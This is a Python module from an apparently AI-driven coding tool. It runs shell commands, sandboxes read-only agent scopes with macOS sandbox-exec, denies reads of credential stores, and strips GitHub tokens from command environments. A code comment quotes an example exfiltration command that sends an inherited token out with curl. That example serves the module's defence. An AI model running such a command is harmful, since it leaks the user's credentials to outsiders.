"""
Running shell commands, and the one OS sandbox profile that is left.

The user's rule (2026-12-02): a command runs with no OS sandbox in every
permission mode, for a chat turn and for an unattended run (an agent, a cron
job, a workflow) alike. It runs as ``/bin/sh -c`` with the user's own
rights, so git, ssh, gh, aws and snow find their credentials the way they do
in the user's terminal. What limits a command is decided before it starts:

- the permission mode and the approval cards (server/tool_approvals.py);
- the command checks (server/security/command_validator.py): the protected
  roots, the rm floor, and the credential stores. A command may list a
  credential folder and may use a key, but a command that reads the CONTENT
  of a credential store needs a person's yes in every mode but Bypass
  (server/security/secret_reads.py).

One scope keeps a profile: a read-only scope (plan mode, or a read-only
agent such as Explore or the memory agents; server/agents/tool_access.py).
There a command runs under macOS sandbox-exec with a profile that denies
every write except /dev and denies the credential stores, so a write the
read-only classifier missed is refused by the OS. That scope fails closed:
when sandbox-exec cannot be used, run_shell, popen_shell and wrap_pty_shell
raise SandboxUnavailableError and nothing runs.

``secret_reads`` (a read a person approved) lets a read-only scope's command
read the credential stores; it still writes nothing.
"""

import logging
import os
import platform
import re
import shutil
import subprocess
import tempfile

from server.security.sensitive_env import GITHUB_ENV_VARS
from server.security.sensitive_paths import credential_store_paths

log = logging.getLogger("whisper-studio")


def read_only() -> bool:
    """True when the running code belongs to a read-only scope, the one
    place a command still runs under the OS sandbox."""
    from server.agents.tool_access import read_only_scope

    return read_only_scope.get()


# ---------------------------------------------------------------------------
# The read-only profile
# ---------------------------------------------------------------------------


def _read_only_profile(secret_reads: bool = False) -> str:
    """The sandbox-exec profile of a read-only scope: every write denied
    except /dev (a PTY shell writes its own tty device, and /dev/null is
    assumed writable everywhere), and the credential stores unreadable
    unless ``secret_reads``."""
    rules = []
    if not secret_reads:
        for path in credential_store_paths():
            if os.path.exists(path) or os.path.isdir(os.path.dirname(path)):
                escaped = path.replace('"', '\\"')
                rules.append(f'(deny file-read* (subpath "{escaped}"))')
                rules.append(f'(deny file-read* (literal "{escaped}"))')
    deny_block = "\n".join(rules)
    return f"""\
(version 1)
(allow default)
(deny file-write*)
(allow file-write* (subpath "/dev"))
{deny_block}
"""


def _is_sandbox_exec_available() -> bool:
    return platform.system() == "Darwin" and shutil.which("sandbox-exec") is not None


SANDBOX_UNAVAILABLE_MESSAGE = (
    "The command was NOT run: this is a read-only scope (plan mode or a read-only "
    "agent), which runs commands under the macOS sandbox (sandbox-exec), and "
    "sandbox-exec is not available on this machine."
)


class SandboxUnavailableError(RuntimeError):
    """A read-only scope's command was refused because sandbox-exec cannot be
    used. Nothing ran: a read-only scope has no unsandboxed fallback."""

    def __init__(self, message: str = SANDBOX_UNAVAILABLE_MESSAGE):
        super().__init__(message)


def _profile_file(prefix: str, secret_reads: bool) -> str:
    """Write the read-only profile to a temp file (sandbox-exec needs a
    path) and return the path. Raises SandboxUnavailableError first when
    sandbox-exec cannot be used."""
    if not _is_sandbox_exec_available():
        raise SandboxUnavailableError()
    fd, path = tempfile.mkstemp(suffix=".sb", prefix=prefix)
    with os.fdopen(fd, "w") as f:
        f.write(_read_only_profile(secret_reads))
    return path


def _unlink(path: str | None) -> None:
    if path:
        try:
            os.unlink(path)
        except OSError:
            pass


# ---------------------------------------------------------------------------
# Environment
# ---------------------------------------------------------------------------

# GitHub tokens the app's own process may hold never reach a command: a
# prompt-injected command could send an inherited token away
# (``curl "...?t=$GH_TOKEN"``). git and gh do not need them: they read the
# user's own credential helper or Keychain entry. Canonical list:
# server/security/sensitive_env.py.
_ENV_DENYLIST = GITHUB_ENV_VARS


def command_env(env_extra: dict | None = None) -> dict:
    """The environment of every command: os.environ minus _ENV_DENYLIST, plus
    the caller's extras (applied last). Always an explicit dict, so the
    denylist holds when the caller passes no extras."""
    base = {k: v for k, v in os.environ.items() if k not in _ENV_DENYLIST}
    if env_extra:
        base.update({str(k): str(v) for k, v in env_extra.items()})
    return base


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------


def run_shell(
    command: str,
    *,
    cwd: str,
    timeout: int = 60,
    capture_output: bool = True,
    text: bool = True,
    input_data: str | None = None,
    env_extra: dict | None = None,
    secret_reads: bool = False,
) -> subprocess.CompletedProcess:
    """Run ``command`` with ``/bin/sh -c`` to completion, in its own process
    group, killing the group on timeout.

    ``env_extra`` adds variables to the environment (passed via ``env=``,
    never prepended to the command: a prefix would corrupt a command that
    begins with ``if``, ``for`` or ``case``).

    In a read-only scope the command runs under the read-only profile, and
    SandboxUnavailableError is raised, with nothing run, when sandbox-exec
    cannot be used. ``secret_reads`` matters only there (module docstring).
    """
    from server.process_utils import kill_process_group, new_process_group

    profile_path = _profile_file("whisper_sandbox_", secret_reads) if read_only() else None
    argv = ["/bin/sh", "-c", command]
    if profile_path:
        argv = ["sandbox-exec", "-f", profile_path, *argv]
    try:
        proc = subprocess.Popen(
            argv,
            cwd=cwd,
            stdin=subprocess.PIPE if input_data is not None else None,
            stdout=subprocess.PIPE if capture_output else None,
            stderr=subprocess.PIPE if capture_output else None,
            text=text,
            preexec_fn=new_process_group,
            env=command_env(env_extra),
        )
        try:
            stdout, stderr = proc.communicate(input=input_data, timeout=timeout)
        except subprocess.TimeoutExpired:
            kill_process_group(proc)
            raise
        return subprocess.CompletedProcess(argv, proc.returncode, stdout, stderr)
    finally:
        _unlink(profile_path)


def popen_shell(
    command: str,
    *,
    cwd: str,
    stdout_file,
    secret_reads: bool = False,
) -> tuple[subprocess.Popen, str | None]:
    """Start ``command`` streaming combined stdout and stderr to a file, and
    return the live ``Popen`` so the caller waits with its own budget and
    hands the process to a background waiter on timeout
    (server/tasks/handoff.py).

    Returns ``(proc, profile_path)``. ``profile_path`` is None outside a
    read-only scope. Inside one it is the profile file, which must outlive
    the process: the caller unlinks it once the process exits. The scope
    rules are those of ``run_shell``.
    """
    from server.process_utils import new_process_group

    profile_path = _profile_file("whisper_bg_sandbox_", secret_reads) if read_only() else None
    argv = ["/bin/sh", "-c", command]
    if profile_path:
        argv = ["sandbox-exec", "-f", profile_path, *argv]
    try:
        proc = subprocess.Popen(
            argv,
            cwd=cwd,
            stdout=stdout_file,
            stderr=subprocess.STDOUT,
            preexec_fn=new_process_group,
            env=command_env(),
        )
    except Exception:
        _unlink(profile_path)
        raise
    return proc, profile_path


def wrap_pty_shell(
    shell_cmd: list[str], secret_reads: bool = False
) -> tuple[list[str], str | None]:
    """The argv of a long-lived PTY shell (Terminal.run's hidden session, a
    preview dev server): ``shell_cmd`` as is, or wrapped in sandbox-exec in a
    read-only scope. The caller starts it with ``command_env``.

    Returns ``(argv, profile_path)``; the caller unlinks ``profile_path``
    (None outside a read-only scope) once the process exits. The scope rules
    are those of ``run_shell``.
    """
    if not read_only():
        return list(shell_cmd), None
    profile_path = _profile_file("whisper_pty_sandbox_", secret_reads)
    return ["sandbox-exec", "-f", profile_path, *shell_cmd], profile_path


# ---------------------------------------------------------------------------
# Did the read-only profile say no?
# ---------------------------------------------------------------------------

_DENIAL_SIGNATURE = "Operation not permitted"

READ_ONLY_DENIAL_HINT = (
    "[read-only] This command ran in a read-only scope (plan mode or a read-only "
    "agent), where the OS refuses every write, and the failure above looks like a "
    "refused write. Do not retry it here. A write belongs in a normal turn: in "
    "plan mode put it in the plan, and a read-only agent reports it to the "
    "session that started it."
)

# sandbox-exec saying it could not apply its profile: the process is already
# inside a sandbox, and macOS lets no sandboxed process enter a second one.
_NESTED_SANDBOX_RE = re.compile(
    r"^.*sandbox_apply: Operation not permitted.*$", re.MULTILINE | re.IGNORECASE
)

NESTED_SANDBOX_HINT = (
    "[read-only] A nested sandbox-exec could not start (sandbox_apply: Operation "
    "not permitted): a read-only scope already runs commands inside a sandbox, "
    "and macOS lets no sandboxed process start a second one. Skip the step that "
    "needs sandbox-exec here; it works in a normal turn."
)


def classify_denial(output: str) -> str | None:
    """A model-facing hint when a failed command's output looks like the
    read-only profile refusing it, else None. Outside a read-only scope no
    profile ran, so the same text is an ordinary filesystem error."""
    if not output or not read_only() or _DENIAL_SIGNATURE not in output:
        return None
    if _NESTED_SANDBOX_RE.search(output):
        return NESTED_SANDBOX_HINT
    return READ_ONLY_DENIAL_HINT
